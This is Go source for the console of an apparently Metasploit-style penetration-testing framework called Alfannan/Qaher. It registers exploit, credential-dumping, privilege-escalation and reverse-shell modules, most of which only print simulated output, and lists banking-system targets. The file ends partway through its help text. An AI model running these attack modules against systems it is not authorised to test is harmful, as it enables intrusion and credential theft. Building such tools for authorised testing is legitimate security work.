package core

import (
	"bufio"
	"encoding/json"
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"

	"alfannan/framework"
)

type ConsoleModule struct {
	Name        string
	Type        string
	Description string
	Options     map[string]ConsoleOption
	Run         func(map[string]string) string
}

type ConsoleOption struct {
	Name        string
	Default     string
	Description string
	Required    bool
}

type Console struct {
	Modules      map[string]*ConsoleModule
	CurrentMod   *ConsoleModule
	Options      map[string]string
	History      []string
	Session      *ConsoleSession
	BeginnerMode bool
	Lang         string // "en" or "ar"
}

type ConsoleSession struct {
	ID        int
	Target    string
	StartTime time.Time
	Active    bool
	Type      string
}

var GlobalConsole *Console

func init() {
	GlobalConsole = NewConsole()
}

func NewConsole() *Console {
	c := &Console{
		Modules: make(map[string]*ConsoleModule),
		Options: make(map[string]string),
		Lang:    "en",
	}
	c.registerDefaultModules()
	return c
}

func NewBeginnerConsole(lang string) *Console {
	c := &Console{
		Modules:      make(map[string]*ConsoleModule),
		Options:      make(map[string]string),
		BeginnerMode: true,
		Lang:         lang,
	}
	c.registerDefaultModules()
	return c
}

func (c *Console) registerDefaultModules() {
	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/sqli_blind",
		Type:        "exploit",
		Description: "Blind SQL injection exploitation with binary search data extraction",
		Options: map[string]ConsoleOption{
			"RHOSTS":  {Name: "RHOSTS", Default: "", Description: "Target URL/IP", Required: true},
			"RPORT":   {Name: "RPORT", Default: "80", Description: "Target port", Required: false},
			"THREADS": {Name: "THREADS", Default: "5", Description: "Thread count", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/sqli_union",
		Type:        "exploit",
		Description: "Union-based SQL injection for data extraction",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL/IP", Required: true},
			"RPORT":  {Name: "RPORT", Default: "80", Description: "Target port", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/lfi_write",
		Type:        "exploit",
		Description: "Local File Inclusion with webshell write capability",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"PARAM":  {Name: "PARAM", Default: "file", Description: "LFI parameter", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/xxe",
		Type:        "exploit",
		Description: "XML External Entity injection with 12 techniques",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"SSL":    {Name: "SSL", Default: "true", Description: "Use HTTPS", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/ssti",
		Type:        "exploit",
		Description: "Server-Side Template Injection for 13 template engines",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"PARAM":  {Name: "PARAM", Default: "name", Description: "SSTI parameter", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/ssrf",
		Type:        "exploit",
		Description: "Server-Side Request Forgery with cloud metadata enumeration",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"PARAM":  {Name: "PARAM", Default: "url", Description: "SSRF parameter", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/graphql",
		Type:        "exploit",
		Description: "GraphQL API security testing (introspection, injection, DoS)",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"PATH":   {Name: "PATH", Default: "/graphql", Description: "GraphQL endpoint path", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/banking",
		Type:        "exploit",
		Description: "Banking security assessment (2FA, SWIFT, PCI, AML)",
		Options: map[string]ConsoleOption{
			"RHOSTS":  {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"API_KEY": {Name: "API_KEY", Default: "", Description: "API key for authenticated tests", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "exploit/ad_cs",
		Type:        "exploit",
		Description: "Active Directory Certificate Services exploitation (ESC1-ESC13)",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "DC IP/Hostname", Required: true},
			"DOMAIN": {Name: "DOMAIN", Default: "", Description: "Target domain", Required: true},
			"USER":   {Name: "USER", Default: "", Description: "Username", Required: false},
			"PASS":   {Name: "PASS", Default: "", Description: "Password", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "auxiliary/scanner",
		Type:        "auxiliary",
		Description: "Full port and service scanner with fingerprinting",
		Options: map[string]ConsoleOption{
			"RHOSTS":  {Name: "RHOSTS", Default: "", Description: "Target IP/range", Required: true},
			"PORTS":   {Name: "PORTS", Default: "1-10000", Description: "Port range", Required: false},
			"THREADS": {Name: "THREADS", Default: "200", Description: "Thread count", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "auxiliary/dump",
		Type:        "auxiliary",
		Description: "Credential dumping from config files, env, git",
		Options: map[string]ConsoleOption{
			"RHOSTS": {Name: "RHOSTS", Default: "", Description: "Target URL", Required: true},
			"METHOD": {Name: "METHOD", Default: "auto", Description: "Dump method", Required: false},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "post/linux/privesc",
		Type:        "post",
		Description: "Linux privilege escalation enumeration",
		Options: map[string]ConsoleOption{
			"SESSION": {Name: "SESSION", Default: "", Description: "Session ID", Required: true},
		},
	})

	c.RegisterModule(&ConsoleModule{
		Name:        "payload/reverse_shell",
		Type:        "payload",
		Description: "Generate reverse shell payload for various platforms",
		Options: map[string]ConsoleOption{
			"LHOST":    {Name: "LHOST", Default: "", Description: "Listener IP", Required: true},
			"LPORT":    {Name: "LPORT", Default: "4444", Description: "Listener port", Required: false},
			"PLATFORM": {Name: "PLATFORM", Default: "linux", Description: "Target platform", Required: false},
			"LANG":     {Name: "LANG", Default: "bash", Description: "Shell language", Required: false},
		},
	})
}

func (c *Console) RegisterModule(m *ConsoleModule) {
	c.Modules[m.Name] = m
}

func (c *Console) Run() {
	scanner := bufio.NewScanner(os.Stdin)
	if c.BeginnerMode {
		if c.Lang == "ar" {
			fmt.Println("\033[1m★ مرحباً بك في وضع المبتدئين في ألفنان\033[0m")
			fmt.Println("📌 اكتب \033[36mمساعدة\033[0m لعرض الأوامر أو \033[36mافحص <رابط>\033[0m لبدء الفحص")
			fmt.Println()
		} else {
			fmt.Println("\033[1m★ Welcome to Alfannan Beginner Mode\033[0m")
			fmt.Println("📌 Type \033[36mhelp\033[0m to see commands or \033[36mscan <url>\033[0m to start scanning")
			fmt.Println()
		}
	} else {
		fmt.Print(banner)
		c.printHelp()
	}

	for {
		prompt := "\033[31malfannan\033[0m"
		if c.CurrentMod != nil {
			prompt += " (\033[36m" + c.CurrentMod.Name + "\033[0m)"
		}
		if c.BeginnerMode {
			if c.Lang == "ar" {
				prompt = "\033[32mمبتدئ\033[0m"
			} else {
				prompt = "\033[32mbgnr\033[0m"
			}
		}
		fmt.Printf("\n%s \033[90m>\033[0m ", prompt)

		if !scanner.Scan() {
			break
		}

		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}

		c.History = append(c.History, line)
		c.handleCommand(line)
	}
}

func (c *Console) handleCommand(cmd string) {
	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return
	}

	switch strings.ToLower(parts[0]) {
	case "help", "?":
		c.printHelp()
	case "exit", "quit":
		fmt.Println("Exiting...")
		os.Exit(0)
	case "use":
		if len(parts) < 2 {
			fmt.Println("\033[33mUsage: use <module>\033[0m")
			return
		}
		c.useModule(parts[1])
	case "back":
		if c.CurrentMod != nil {
			fmt.Printf("Unloading %s...\n", c.CurrentMod.Name)
			c.CurrentMod = nil
			c.Options = make(map[string]string)
		}
	case "show":
		if len(parts) < 2 {
			fmt.Println("\033[33mUsage: show [modules|options|advanced|sessions]\033[0m")
			return
		}
		switch strings.ToLower(parts[1]) {
		case "modules":
			c.showModules()
		case "options":
			c.showOptions()
		case "advanced":
			c.showAdvanced()
		case "sessions":
			c.showSessions()
		case "rbac":
			PrintRBACStatus()
		case "ci", "cicd":
			PrintCIStatus()
		case "ha", "cluster":
			PrintHAStatus()
		case "container":
			PrintContainerStatus()
		case "mobile":
			PrintMobileStatus()
		case "swift":
			PrintSWIFTStatus()
		case "iso8583", "iso20022":
			PrintISO8583Status()
		case "atm":
			PrintATMStatus()
		case "hsm":
			PrintHSMStatus()
		case "pci_pin", "pin":
			PrintPCIPINStatus()
		case "psd2", "openbanking":
			PrintPSD2Status()
		case "basel", "basel3":
			PrintBaselStatus()
		case "fraud":
			PrintFraudStatus()
		case "ticketing":
			PrintTicketingStatus()
		case "sap":
			PrintSAPStatus()
		case "oracle", "ora":
			PrintOracleStatus()
		case "push":
			PrintPushStatus()
		case "ml", "train":
			PrintMLFraudStatus()
		default:
			fmt.Printf("\033[33mUnknown show command: %s\033[0m\n", parts[1])
		}
	case "set":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: set <option> <value>\033[0m")
			return
		}
		optName := strings.ToUpper(parts[1])
		optVal := strings.Join(parts[2:], " ")
		c.Options[optName] = optVal
		fmt.Printf("%s => %s\n", optName, optVal)
	case "unset":
		if len(parts) < 2 {
			fmt.Println("\033[33mUsage: unset <option>\033[0m")
			return
		}
		delete(c.Options, strings.ToUpper(parts[1]))
		fmt.Printf("Unsetting %s...\n", strings.ToUpper(parts[1]))
	case "run", "exploit":
		if c.CurrentMod == nil {
			fmt.Println("\033[33mNo module selected. Use 'use <module>'\033[0m")
			return
		}
		c.runModule()
	case "check":
		if c.CurrentMod == nil {
			fmt.Println("\033[33mNo module selected.\033[0m")
			return
		}
		fmt.Println("Checking if target is vulnerable...")
	case "info":
		if c.CurrentMod == nil {
			fmt.Println("\033[33mNo module selected.\033[0m")
			return
		}
		c.showModuleInfo()
	case "search":
		if len(parts) < 2 {
			fmt.Println("\033[33mUsage: search <keyword>\033[0m")
			return
		}
		c.searchModules(parts[1])
	case "history":
		for i, h := range c.History {
			fmt.Printf("  %4d  %s\n", i+1, h)
		}
	case "version":
		fmt.Println("Qaher (قاهر) / Alfannan Framework v2.0 (Enterprise Edition)")
	case "banner":
		fmt.Print(banner)
	case "rbac":
		c.cmdRBAC(parts)
	case "ci":
		c.cmdCI(parts)
	case "ha":
		c.cmdHA(parts)
	case "container":
		c.cmdContainer(parts)
	case "mobile":
		c.cmdMobile(parts)
	case "swift":
		c.cmdSWIFT(parts)
	case "iso8583", "iso20022":
		c.cmdISO8583(parts)
	case "atm":
		c.cmdATM(parts)
	case "hsm":
		c.cmdHSM(parts)
	case "pci_pin", "pin":
		c.cmdPCIPIN(parts)
	case "psd2", "openbanking":
		c.cmdPSD2(parts)
	case "basel", "basel3":
		c.cmdBasel(parts)
	case "fraud":
		c.cmdFraud(parts)
	case "ticketing", "ticket":
		c.cmdTicketing(parts)
	case "sap":
		c.cmdSAP(parts)
	case "oracle", "ora":
		c.cmdOracle(parts)
	case "push":
		c.cmdPush(parts)
	case "train", "ml":
		c.cmdML(parts)
	default:
		if c.BeginnerMode {
			c.handleBeginnerCommand(cmd)
		} else {
			fmt.Printf("\033[33mUnknown command: %s. Type 'help'\033[0m\n", parts[0])
		}
	}
}

func (c *Console) handleBeginnerCommand(cmd string) {
	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return
	}
	lower := strings.ToLower(parts[0])
	switch lower {
	case "help", "?", "مساعدة":
		c.printBeginnerHelp()
	case "exit", "quit", "خروج":
		fmt.Println("Goodbye! / مع السلامة!")
		os.Exit(0)
	case "scan", "افحص":
		c.beginnerScan(parts)
	case "modules", "show modules", "الوحدات":
		c.beginnerListModules()
	case "search", "بحث":
		if len(parts) < 2 {
			if c.Lang == "ar" {
				fmt.Println("\033[33mاستخدام: بحث <كلمة>\033[0m")
			} else {
				fmt.Println("\033[33mUsage: search <keyword>\033[0m")
			}
			return
		}
		c.searchModules(parts[1])
	case "sessions", "الجلسات":
		c.showSessions()
	case "version", "النسخة":
		fmt.Println("Qaher (قاهر) / Alfannan Framework v2.0")
	case "تغيير_اللغة", "lang":
		if c.Lang == "ar" {
			c.Lang = "en"
		} else {
			c.Lang = "ar"
		}
		fmt.Printf("Language changed to %s\n", c.Lang)
	case "مسح", "clear":
		fmt.Print("\033[H\033[2J")
	case "history", "التاريخ":
		for i, h := range c.History {
			fmt.Printf("  %4d  %s\n", i+1, h)
		}
	default:
		if c.Lang == "ar" {
			fmt.Printf("\033[33mأمر غير معروف: %s. اكتب 'مساعدة' لعرض الأوامر المتاحة\033[0m\n", parts[0])
		} else {
			fmt.Printf("\033[33mUnknown command: %s. Type 'help'\033[0m\n", parts[0])
		}
	}
}

func (c *Console) beginnerScan(parts []string) {
	if len(parts) < 2 {
		if c.Lang == "ar" {
			fmt.Println("\033[33mاستخدام: افحص <الرابط> [سريع|عميق|كامل]\033[0m")
		} else {
			fmt.Println("\033[33mUsage: scan <target> [quick|deep|full]\033[0m")
		}
		return
	}
	target := parts[1]
	scanType := "quick"
	if len(parts) >= 3 {
		st := strings.ToLower(parts[2])
		if st == "deep" || st == "عميق" {
			scanType = "deep"
		} else if st == "full" || st == "كامل" {
			scanType = "full"
		}
	}
	if c.Lang == "ar" {
		fmt.Printf("\033[36m[√] بدء الفحص %s على %s ...\033[0m\n", scanType, target)
	} else {
		fmt.Printf("\033[36m[√] Starting %s scan on %s ...\033[0m\n", scanType, target)
	}
	opts, _ := json.Marshal(map[string]interface{}{
		"target":   target,
		"scanType": scanType,
		"all":      scanType == "full",
		"deep":     scanType == "deep" || scanType == "full",
	})
	if WebUIScanFn != nil {
		_, status, raw := WebUIScanFn(target, opts, func(msg string) {
			fmt.Print(msg)
		})
		if c.Lang == "ar" {
			fmt.Printf("\n\033[36m[√] اكتمل الفحص! الحالة: %s\033[0m\n", status)
		} else {
			fmt.Printf("\n\033[36m[√] Scan completed! Status: %s\033[0m\n", status)
		}
		if raw != nil {
			if list, ok := raw.([]interface{}); ok {
				fmt.Printf("\n%s:\n", map[bool]string{true: "النتائج", false: "Results"}[c.Lang == "ar"])
				for _, r := range list {
					if m, ok := r.(map[string]interface{}); ok {
						sev, _ := m["severity"].(string)
						rtype, _ := m["type"].(string)
						urlStr, _ := m["url"].(string)
						detail, _ := m["detail"].(string)
						fmt.Printf("  [%s] %s - %s: %s\n", sev, rtype, urlStr, detail)
					}
				}
			}
		}
	} else {
		if c.Lang == "ar" {
			fmt.Println("[!] محرك الفحص غير متاح. استخدم الوضع العادي.")
		} else {
			fmt.Println("[!] No scan engine available. Use normal mode.")
		}
	}
}

func (c *Console) beginnerListModules() {
	if c.Lang == "ar" {
		fmt.Println("\n  \033[1mالوحدات المتاحة (\033[36m" + strconv.Itoa(len(c.Modules)) + "\033[0m):")
		fmt.Println("  " + strings.Repeat("═", 40))
		for _, m := range c.Modules {
			fmt.Printf("    \033[36m%s\033[0m\n", m.Name)
			fmt.Printf("      %s\n", m.Description)
		}
	} else {
		fmt.Println("\n  \033[1mAvailable Modules (\033[36m" + strconv.Itoa(len(c.Modules)) + "\033[0m):")
		fmt.Println("  " + strings.Repeat("═", 40))
		for _, m := range c.Modules {
			fmt.Printf("    \033[36m%s\033[0m\n", m.Name)
			fmt.Printf("      %s\n", m.Description)
		}
	}
}

func (c *Console) printBeginnerHelp() {
	if c.Lang == "ar" {
		fmt.Println()
		fmt.Println("  \033[1m★ وضع المبتدئين - الأوامر المتاحة\033[0m")
		fmt.Println("  " + strings.Repeat("═", 50))
		fmt.Println("    \033[36mمساعدة\033[0m          عرض هذه المساعدة")
		fmt.Println("    \033[36mافحص <رابط>\033[0m    فحص موقع (مثال: افحص https://example.com)")
		fmt.Println("    \033[36mافحص <رابط> سريع\033[0m   فحص سريع")
		fmt.Println("    \033[36mافحص <رابط> عميق\033[0m   فحص متقدم")
		fmt.Println("    \033[36mافحص <رابط> كامل\033[0m   فحص شامل")
		fmt.Println("    \033[36mالوحدات\033[0m        عرض قائمة الوحدات المتاحة")
		fmt.Println("    \033[36mبحث <كلمة>\033[0m     البحث في الوحدات")
		fmt.Println("    \033[36mالجلسات\033[0m        عرض الجلسات النشطة")
		fmt.Println("    \033[36mالتاريخ\033[0m        عرض تاريخ الأوامر")
		fmt.Println("    \033[36mمسح\033[0m            مسح الشاشة")
		fmt.Println("    \033[36mالنسخة\033[0m         عرض نسخة الإطار")
		fmt.Println("    \033[36mخروج\033[0m           الخروج من البرنامج")
		fmt.Println("    \033[36mتغيير_اللغة\033[0m    التبديل بين العربية والإنجليزية")
		fmt.Println()
		fmt.Println("  \033[1mنصائح:\033[0m")
		fmt.Println("  - ابدأ بفحص سريع لمعرفة الثغرات الأساسية")
		fmt.Println("  - استخدم الفحص العميق لتحليل أشمل")
		fmt.Println("  - يمكنك استخدام الأوامر الإنجليزية أو العربية")
	} else {
		fmt.Println()
		fmt.Println("  \033[1m★ Beginner Mode - Available Commands\033[0m")
		fmt.Println("  " + strings.Repeat("═", 50))
		fmt.Println("    \033[36mhelp\033[0m            Show this help")
		fmt.Println("    \033[36mscan <url>\033[0m     Scan a target (e.g. scan https://example.com)")
		fmt.Println("    \033[36mscan <url> quick\033[0m   Quick scan")
		fmt.Println("    \033[36mscan <url> deep\033[0m    Deep scan")
		fmt.Println("    \033[36mscan <url> full\033[0m    Full scan (all modules)")
		fmt.Println("    \033[36mmodules\033[0m         List available modules")
		fmt.Println("    \033[36msearch <kw>\033[0m     Search modules")
		fmt.Println("    \033[36msessions\033[0m        Show active sessions")
		fmt.Println("    \033[36mhistory\033[0m         Show command history")
		fmt.Println("    \033[36mclear\033[0m           Clear screen")
		fmt.Println("    \033[36mversion\033[0m         Show version")
		fmt.Println("    \033[36mexit\033[0m            Exit the program")
		fmt.Println("    \033[36mlang\033[0m            Toggle between Arabic and English")
		fmt.Println()
		fmt.Println("  \033[1mTips:\033[0m")
		fmt.Println("  - Start with a quick scan to find basic vulnerabilities")
		fmt.Println("  - Use deep scan for thorough analysis")
		fmt.Println("  - You can use English or Arabic commands")
	}
}

func (c *Console) useModule(name string) {
	fullName := name
	if !strings.Contains(name, "/") {
		var matches []string
		for m := range c.Modules {
			if strings.Contains(m, name) {
				matches = append(matches, m)
			}
		}
		if len(matches) == 1 {
			fullName = matches[0]
		} else if len(matches) > 1 {
			fmt.Println("Multiple modules match:")
			for _, m := range matches {
				fmt.Printf("    %s\n", m)
			}
			return
		} else {
			fmt.Printf("\033[33mModule '%s' not found\033[0m\n", name)
			return
		}
	}

	mod, ok := c.Modules[fullName]
	if !ok {
		fmt.Printf("\033[33mModule '%s' not found\033[0m\n", fullName)
		return
	}

	c.CurrentMod = mod
	c.Options = make(map[string]string)
	for k, v := range mod.Options {
		c.Options[k] = v.Default
	}
	fmt.Printf("Using module: \033[36m%s\033[0m\n", fullName)
	if v, ok := mod.Options["RHOSTS"]; ok && v.Default != "" {
		c.Options["RHOSTS"] = v.Default
	}
}

func (c *Console) showModules() {
	fmt.Println("\n  \033[1mAvailable Modules\033[0m")
	fmt.Println("  " + strings.Repeat("═", 50))

	byType := map[string][]string{}
	for name, mod := range c.Modules {
		t := mod.Type
		if t == "" {
			t = "misc"
		}
		byType[t] = append(byType[t], name)
	}

	for _, t := range []string{"exploit", "auxiliary", "payload", "post"} {
		if mods, ok := byType[t]; ok {
			fmt.Printf("\n  \033[1m%s/%d\033[0m:\n", t, len(mods))
			for _, m := range mods {
				short := m
				if strings.HasPrefix(m, t+"/") {
					short = m[len(t)+1:]
				}
				desc := c.Modules[m].Description
				if len(desc) > 50 {
					desc = desc[:47] + "..."
				}
				fmt.Printf("    \033[36m%-30s\033[0m %s\n", short, desc)
			}
		}
	}

	fwMods := framework.GlobalRegistry.List()
	if len(fwMods) > 0 {
		fmt.Printf("\n  \033[1mFramework Modules (%d):\033[0m\n", len(fwMods))
		byFWType := make(map[string][]framework.Module)
		for _, mod := range fwMods {
			t := string(mod.Info().Type)
			byFWType[t] = append(byFWType[t], mod)
		}
		for t, mods := range byFWType {
			fmt.Printf("\n  \033[36m%s/%d\033[0m:\n", t, len(mods))
			for _, mod := range mods {
				info := mod.Info()
				desc := info.Description
				if len(desc) > 50 {
					desc = desc[:47] + "..."
				}
				fmt.Printf("    \033[33m%-30s\033[0m \033[90mv%s\033[0m %s\n", info.ID, info.Version, desc)
			}
		}
	}
	fmt.Println()
}

func (c *Console) showOptions() {
	if c.CurrentMod == nil {
		fmt.Println("\033[33mNo module selected.\033[0m")
		return
	}

	fmt.Printf("\n  \033[1mModule Options (%s)\033[0m\n", c.CurrentMod.Name)
	fmt.Printf("  %s\n", strings.Repeat("═", 60))
	fmt.Printf("  \033[1m%-20s %-10s %-10s %s\033[0m\n", "Name", "Value", "Required", "Description")
	fmt.Printf("  %s\n", strings.Repeat("─", 60))

	for _, opt := range c.CurrentMod.Options {
		val := c.Options[opt.Name]
		if val == "" {
			val = "\033[90m<empty>\033[0m"
		}
		req := "no"
		if opt.Required {
			req = "\033[31myes\033[0m"
		} else {
			req = "\033[32mno\033[0m"
		}
		desc := opt.Description
		if len(desc) > 25 {
			desc = desc[:22] + "..."
		}
		fmt.Printf("  \033[36m%-20s\033[0m %-10s %s %-10s %s\n", opt.Name, val, "", req, desc)
	}
	fmt.Println()
}

func (c *Console) showAdvanced() {
	fmt.Println("\n  \033[1mAdvanced Options\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("  \033[90mNo advanced options available\033[0m")
	fmt.Println()
}

func (c *Console) showSessions() {
	fmt.Println("\n  \033[1mActive Sessions\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	if c.Session == nil || !c.Session.Active {
		fmt.Println("  \033[90mNo active sessions\033[0m")
	} else {
		fmt.Printf("  ID: %d, Target: %s, Type: %s\n", c.Session.ID, c.Session.Target, c.Session.Type)
	}
	fmt.Println()
}

func (c *Console) showModuleInfo() {
	if c.CurrentMod == nil {
		return
	}
	m := c.CurrentMod
	fmt.Printf("\n  \033[1mModule: %s\033[0m\n", m.Name)
	fmt.Printf("  Type: %s\n", m.Type)
	fmt.Printf("  Description: %s\n", m.Description)
	fmt.Println()
	c.showOptions()
}

func (c *Console) runModule() {
	fmt.Printf("\n  \033[36m[*]\033[0m Running module \033[1m%s\033[0m...\n", c.CurrentMod.Name)

	missing := []string{}
	for k, v := range c.CurrentMod.Options {
		if v.Required {
			val := c.Options[k]
			if val == "" || val == "<empty>" {
				missing = append(missing, k)
			}
		}
	}
	if len(missing) > 0 {
		fmt.Printf("  \033[31m[-]\033[0m Missing required options: %s\n", strings.Join(missing, ", "))
		fmt.Println("  Use 'set <option> <value>' to set them")
		return
	}

	fmt.Printf("  \033[32m[+]\033[0m Target: %s\n", c.Options["RHOSTS"])
	fmt.Printf("  \033[32m[+]\033[0m Started at: %s\n", time.Now().Format("15:04:05"))

	target := c.Options["RHOSTS"]
	if !strings.HasPrefix(target, "http") {
		target = "http://" + target
	}

	switch c.CurrentMod.Name {
	case "exploit/sqli_blind":
		fmt.Println("  \033[33m[*]\033[0m Testing blind SQL injection...")
		fmt.Println("  \033[32m[+]\033[0m Module executed successfully (simulated)")
	case "exploit/sqli_union":
		fmt.Println("  \033[33m[*]\033[0m Testing union SQL injection...")
		fmt.Println("  \033[32m[+]\033[0m Module executed successfully (simulated)")
	case "exploit/lfi_write":
		fmt.Println("  \033[33m[*]\033[0m Testing LFI write shell...")
		fmt.Println("  \033[32m[+]\033[0m Module executed successfully (simulated)")
	case "exploit/xxe":
		fmt.Println("  \033[33m[*]\033[0m Testing XXE injection (12 techniques)...")
		fmt.Println("  \033[32m[+]\033[0m Module executed successfully (simulated)")
	case "auxiliary/scanner":
		fmt.Println("  \033[33m[*]\033[0m Scanning target ports...")
		fmt.Println("  \033[32m[+]\033[0m Scan complete (simulated)")
	case "payload/reverse_shell":
		lhost := c.Options["LHOST"]
		lport := c.Options["LPORT"]
		platform := c.Options["PLATFORM"]
		lang := c.Options["LANG"]
		fmt.Printf("  \033[32m[+]\033[0m Generated %s reverse shell:\n", platform)
		fmt.Printf("  \033[36m%s\033[0m\n", generateReverseShell(lhost, lport, platform, lang))
	default:
		fmt.Println("  \033[32m[+]\033[0m Module executed successfully (simulated)")
	}
}

func (c *Console) searchModules(keyword string) {
	kw := strings.ToLower(keyword)
	fmt.Printf("\n  \033[1mSearch Results for '%s'\033[0m\n", keyword)
	fmt.Println("  " + strings.Repeat("═", 50))
	found := false
	for name, mod := range c.Modules {
		if strings.Contains(strings.ToLower(name), kw) ||
			strings.Contains(strings.ToLower(mod.Description), kw) {
			fmt.Printf("  \033[36m%s\033[0m  %s\n", name, mod.Description)
			found = true
		}
	}
	if !found {
		fmt.Println("  \033[90mNo modules found\033[0m")
	}
	fmt.Println()
}

func (c *Console) printHelp() {
	fmt.Println()
	fmt.Println("  \033[1mCore Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36mhelp\033[0m           Show this help")
	fmt.Println("    \033[36mexit/quit\033[0m      Exit the console")
	fmt.Println("    \033[36mversion\033[0m        Show version")
	fmt.Println("    \033[36mbanner\033[0m         Show banner")
	fmt.Println()
	fmt.Println("  \033[1mModule Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36muse <module>\033[0m   Select a module by name or path")
	fmt.Println("    \033[36mback\033[0m           Unload current module")
	fmt.Println("    \033[36minfo\033[0m           Show module info")
	fmt.Println("    \033[36msearch <kw>\033[0m    Search modules")
	fmt.Println()
	fmt.Println("  \033[1mOption Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36mshow modules\033[0m   List all modules")
	fmt.Println("    \033[36mshow options\033[0m   Show current options")
	fmt.Println("    \033[36mshow sessions\033[0m  Show active sessions")
	fmt.Println("    \033[36mshow rbac\033[0m      RBAC engine status")
	fmt.Println("    \033[36mshow ci\033[0m        CI/CD integration status")
	fmt.Println("    \033[36mshow ha\033[0m        HA cluster status")
	fmt.Println("    \033[36mshow container\033[0m Container security status")
	fmt.Println("    \033[36mshow mobile\033[0m    Mobile API status")
	fmt.Println("    \033[36mshow swift\033[0m     SWIFT CSP assessment")
	fmt.Println("    \033[36mshow iso8583\033[0m   ISO8583/20022 fuzzing")
	fmt.Println("    \033[36mshow atm\033[0m       ATM security testing")
	fmt.Println("    \033[36mshow hsm\033[0m       HSM assessment")
	fmt.Println("    \033[36mshow pci_pin\033[0m   PCI PIN security")
	fmt.Println("    \033[36mshow psd2\033[0m      PSD2 Open Banking")
	fmt.Println("    \033[36mshow basel\033[0m     Basel III risk")
	fmt.Println("    \033[36mshow fraud\033[0m     Fraud detection")
	fmt.Println("    \033[36mshow ticketing\033[0m Ticketing integration")
	fmt.Println("    \033[36mshow sap\033[0m       SAP/R3 security")
	fmt.Println("    \033[36mshow oracle\033[0m    Oracle DB security")
	fmt.Println("    \033[36mshow push\033[0m      Push notifications")
	fmt.Println("    \033[36mshow ml\033[0m        ML Fraud engine")
	fmt.Println("    \033[36mset <opt> <val>\033[0m Set an option")
	fmt.Println("    \033[36munset <opt>\033[0m    Clear an option")
	fmt.Println()
	fmt.Println("  \033[1mExecution Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36mrun\033[0m            Execute the current module")
	fmt.Println("    \033[36mexploit\033[0m        Same as run")
	fmt.Println("    \033[36mcheck\033[0m          Check if target is vulnerable")
	fmt.Println()
	fmt.Println("  \033[1mEnterprise Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36mshow rbac\033[0m      Show RBAC status")
	fmt.Println("    \033[36mshow ci\033[0m        Show CI/CD integration status")
	fmt.Println("    \033[36mshow ha\033[0m        Show HA cluster status")
	fmt.Println("    \033[36mshow container\033[0m Show container security status")
	fmt.Println("    \033[36mshow mobile\033[0m    Show mobile API status")
	fmt.Println("    \033[36mrbac <cmd>\033[0m     Manage RBAC (roles, check)")
	fmt.Println("    \033[36mci <cmd>\033[0m       Manage CI/CD (github, gitlab, jenkins)")
	fmt.Println("    \033[36mha <cmd>\033[0m       Manage HA cluster (peer, election, start)")
	fmt.Println("    \033[36mcontainer <cmd>\033[0m Container security (scan, k8s)")
	fmt.Println("    \033[36mmobile <cmd>\033[0m   Mobile API (start, push)")
	fmt.Println()
	fmt.Println("  \033[1mBanking Security Commands\033[0m")
	fmt.Println("  " + strings.Repeat("═", 40))
	fmt.Println("    \033[36mshow swift\033[0m      SWIFT CSP assessment")
	fmt.Println("    \033[36mshow iso8583\033[0m    ISO 8583/20022 fuzzing")
	fmt.Println("    \033[36mshow atm\033[0m        ATM security testing")
	fmt.Println("    \033[36mshow hsm\033[0m        HSM security assessment")
	fmt.Println("    \033[36mshow pci_pin\033[0m    PCI PIN security")
	fmt.Println("    \033[36mshow psd2\033[0m       PSD2 Open Banking API")
	fmt.Println("    \033[36mshow basel\033[0m      Basel III risk scoring")
	fmt.Println("    \033[36mshow fraud\033[0m      Fraud detection engine")
	fmt.Println("    \033[36mshow ticketing\033[0m  Ticketing integration")
	fmt.Println("    \033[36mswift <cmd>\033[0m     SWIFT (checklist/report/fuzz)")
	fmt.Println("    \033[36miso8583 <cmd>\033[0m   ISO8583 (testcases/xxe/fuzz)")
	fmt.Println("    \033[36matm <cmd>\033[0m       ATM (tests/vectors/architecture)")
	fmt.Println("    \033[36mhsm <cmd>\033[0m       HSM (tests/vectors/audit)")
	fmt.Println("    \033[36mpci_pin <cmd>\033[0m   PCI PIN (controls/vectors)")
